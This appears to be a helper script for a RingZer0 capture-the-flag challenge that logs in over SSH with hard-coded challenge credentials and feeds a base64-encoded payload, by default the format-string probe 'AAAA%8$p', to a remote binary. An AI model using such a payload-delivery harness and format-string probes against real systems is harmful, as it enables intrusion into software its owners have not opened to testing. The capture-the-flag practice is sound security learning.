#!/usr/bin/env python3
import base64
import sys

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10168
USER = "x64_user"
PASS = "rztpwnx64"


REMOTE = (
    "import base64,subprocess,sys;"
    "payload=base64.b64decode(sys.argv[1]);"
    "p=subprocess.Popen([b'/Challenges/level4',payload],stdout=subprocess.PIPE,stderr=subprocess.PIPE);"
    "out,err=p.communicate(timeout=5);"
    "sys.stdout.buffer.write(out);"
    "sys.stderr.buffer.write(err);"
    "sys.exit(p.returncode if p.returncode>=0 else 128-p.returncode)"
)


def run_payload(payload: bytes) -> tuple[int, bytes, bytes]:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASS, timeout=15, banner_timeout=15, auth_timeout=15, look_for_keys=False, allow_agent=False)
    try:
        b64 = base64.b64encode(payload).decode()
        cmd = "python3 -c " + repr(REMOTE) + " " + repr(b64)
        _stdin, stdout, stderr = client.exec_command(cmd, timeout=10)
        out = stdout.read()
        err = stderr.read()
        rc = stdout.channel.recv_exit_status()
        return rc, out, err
    finally:
        client.close()


if __name__ == "__main__":
    payload = base64.b64decode(sys.argv[1]) if len(sys.argv) > 1 else b"AAAA%8$p"
    rc, out, err = run_payload(payload)
    print(f"rc={rc}")
    print(out.decode("latin-1", "replace"))
    if err:
        print(err.decode("latin-1", "replace"), file=sys.stderr)
